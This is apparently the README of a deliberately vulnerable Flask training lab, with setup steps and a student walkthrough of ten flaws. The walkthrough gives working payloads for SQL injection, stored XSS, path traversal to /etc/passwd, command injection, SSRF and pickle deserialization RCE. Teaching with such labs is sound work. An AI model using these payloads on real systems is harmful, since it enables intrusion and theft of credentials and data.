# Login Lab (Flask + SQLite)

A deliberately vulnerable web hacking lab for teaching auth bypasses and common web
vulnerabilities. **Trusted LAN only by default.** Do not port-forward this to the
internet.

> **DANGER — real RCE included.** The command-injection (`/tools/ping`) and pickle
> deserialization (`/preferences`) exercises execute code on the host. Run the lab in a
> disposable container or VM. See the Docker section below. Never expose it publicly
> without isolation.

## Instructor

### Quick start (local + optional public tunnel)

```bash
./start_lab.sh
```

This seeds the DB if needed, starts the Flask app, starts a Cloudflare quick tunnel,
and prints both the local and public URLs. The public URL is random and changes every
time the tunnel restarts; the machine must stay on while students use it.

### Fresh clone (new machine)

```bash
git clone <repo-url> loginbypass
cd loginbypass

# Optional: download the tunnel binary for this OS/arch
./bin/get_cloudflared.sh

# Recommended: run inside Docker (contains the RCE)
docker build -t login-lab .
docker run --rm -p 5000:5000 login-lab
```

Or run directly with Python:

```bash
python3 -m venv .venv && . .venv/bin/activate
pip install -r requirements.txt
python seed.py
python app.py
```

`lab.db` and `bin/cloudflared` are intentionally not committed: `seed.py` recreates the
database, and `bin/get_cloudflared.sh` downloads the tunnel binary for your OS/arch.

### Docker (recommended — contains the RCE)

```bash
docker build -t login-lab .
docker run --rm -p 5000:5000 login-lab
```

Then start the tunnel against `http://localhost:5000` as usual. The internal SSRF
service (`127.0.0.1:5001`) stays inside the container.

### Manual start (LAN only)

```bash
pip install flask
python seed.py
python app.py
```

The server binds `0.0.0.0:5000` with `debug=False`. Each student gets their own Flask
session cookie, so multiple students can use the same instance.

Find the LAN IP:

- Linux: `ip addr`
- Windows: `ipconfig`

Open the port if your firewall blocks it:

```bash
sudo ufw allow 5000/tcp
```

Verify from another machine:

```bash
curl http://<ip>:5000/health
# {"ok":true}
```

Also confirm the provided template is served unchanged:

```bash
curl http://<ip>:5000/login | grep VULN   # must print 5 lines
```

### Remote students (Cloudflare quick tunnel)

For students who are not on the LAN, `start_lab.sh` also launches:

```bash
./bin/cloudflared tunnel --url http://localhost:5000 --no-autoupdate
```

If `bin/cloudflared` is missing (fresh clone), the start scripts download it
automatically with `bin/get_cloudflared.sh`.

The public URL looks like `https://<random-words>.trycloudflare.com/`. Read it from the
script output or `/tmp/cloudflared.log`.

**This is a public, unauthenticated URL.** The app is intentionally vulnerable (SQLi,
open redirect, no CSRF), so anyone with the link can attack it. Only share it with your
class, keep the tunnel up only during the session, and stop it afterwards. For a safer
option, put Cloudflare Access (email PIN) in front of a named tunnel or use a VPN.

Stop everything when class ends:

```bash
pkill -f "cloudflared tunnel"
pkill -f "python3 app.py"
```

The quick-tunnel hostname changes on every restart, so re-share the new URL with
students each session.

### Accounts

| username | password     | role    | portal   |
|----------|--------------|---------|----------|
| alice    | Password123! | student | portal-a |
| bob      | Password123! | student | portal-b |
| admin    | Adm1nPass!   | admin   | portal-a |
| demo     | 123456       | student | portal-a |
| 100001   | Password123! | student | portal-a |
| 100002   | Password123! | student | portal-b |

`100001` / `100002` are realistic 6-digit Student IDs and pass the browser's
6-digit rule, so they can log in through the normal UI.

Passwords are compared in plaintext on purpose (no bcrypt) so students can read the
DB/seed. This is a lab, not a template for production.

## Student

URL (LAN): `http://<instructor-ip>:5000/`
URL (remote): `https://<random-words>.trycloudflare.com/` (shared by the instructor)

Lab accounts (given to you by the instructor):

| username | password     |
|----------|--------------|
| alice    | Password123! |
| bob      | Password123! |
| admin    | Adm1nPass!   |
| demo     | 123456       |
| 100001   | Password123! |
| 100002   | Password123! |

Use `100001` / `100002` for a normal login (they pass the 6-digit rule). `demo` is
also leaked in the page source (VULN E). For the other accounts, the browser's
6-digit rule blocks them — use Burp/curl or `form.submit()` to bypass it (VULN 1/D).

Set your browser to proxy through Burp, turn Intercept on, and browse to the lab.
Send `POST /verifylogin` to Repeater and try the following.

### VULN 1 — Client-side-only username format validation

- Repeater: change `username` to `alice` (5 chars) or `abc`.
- Expected: request reaches the DB and returns `401 Invalid credentials` (not a `400`).
  The 6-digit rule exists only in jQuery Validate.

### VULN 2 — Open redirect

- Repeater: set `redirect=https://example.com` (or any URL).
- Expected: `302` with `Location: https://example.com`.

### VULN 3 — SQL injection

- Repeater body: `username=admin' --&password=x&csrf=&redirect=&cid=`
- Expected: `302` to `/dashboard` plus a session cookie for `admin`.
  (The query becomes `... username = 'admin' --' AND password_hash = 'x'`.)

### VULN 4 — CSRF token not validated

- Repeater: delete the `csrf` field from the body entirely.
- Expected: login still succeeds (`302`). No server-issued token exists.

### VULN 5 — Tenant switch without membership check

- Repeater: `username=100001&password=Password123!&cid=2` (or `alice` after bypassing
  the client rule)
- Expected: `302` to `/dashboard`; the dashboard shows `portal-b`, even though
  `100001` belongs to portal-a.

### VULN 6 — Stored XSS (`/notes`)

- Post a note with body `<script>alert(document.domain)</script>`.
- The note is stored in SQLite and rendered with `|safe` (`templates/notes.html`), so it
  executes for every student in that portal.
- Notes are per-portal, so combine with VULN 5 (`cid=2`) to see another tenant's notes.
- Useful payloads: `<img src=x onerror=alert(document.domain)>`,
  `<script>fetch('/logout')</script>`, and reading the JS-visible `lab_csrf` cookie.

### VULN 7 — Path traversal / LFI / RFI (`/materials`)

- LFI: `/materials?file=flag_lfi.txt` → `LAB{lfi_path_traversal_9f3a}`
- Traversal: `/materials?file=../app.py` (leaks `SECRET_KEY`),
  `/materials?file=/etc/passwd`
- RFI: `/materials?file=http://127.0.0.1:5001/flag` → `LAB{rfi_remote_include}`

### VULN 8 — OS command injection (`/tools/ping`)

- Normal: `host=127.0.0.1`
- Injection: `host=127.0.0.1; id`
- Flag: `host=127.0.0.1; cat labfiles/flag_cmd.txt` → `LAB{command_injection_c1d2}`

### VULN 9 — SSRF (`/tools/fetch`)

- The internal metadata service listens on `127.0.0.1:5001` and is not tunneled.
- `url=http://127.0.0.1:5001/metadata` → fake keys + `LAB{ssrf_internal_metadata}`
- `url=http://127.0.0.1:5001/admin` → `LAB{ssrf_internal_admin}`

### VULN 10 — Insecure deserialization (`/preferences`)

- Saving preferences sets a base64 pickle in the `prefs` cookie (not HttpOnly).
- Generate a payload:

  ```bash
  python3 exploits/pickle_gen.py "id; cat labfiles/flag_pickle.txt"
  ```

- Send it as `Cookie: prefs=<output>` on `GET /preferences`; the command output is shown
  as "Loaded preferences: ..." (`LAB{insecure_deserialization_7b1e}`).

> Shared lab: do not modify the DB and do not tamper with other students' sessions.
> The RCE exercises run as the lab user — keep the lab in Docker/VM.

## Reset

Re-run `python seed.py` (it deletes and recreates `lab.db`) then restart `python app.py`.
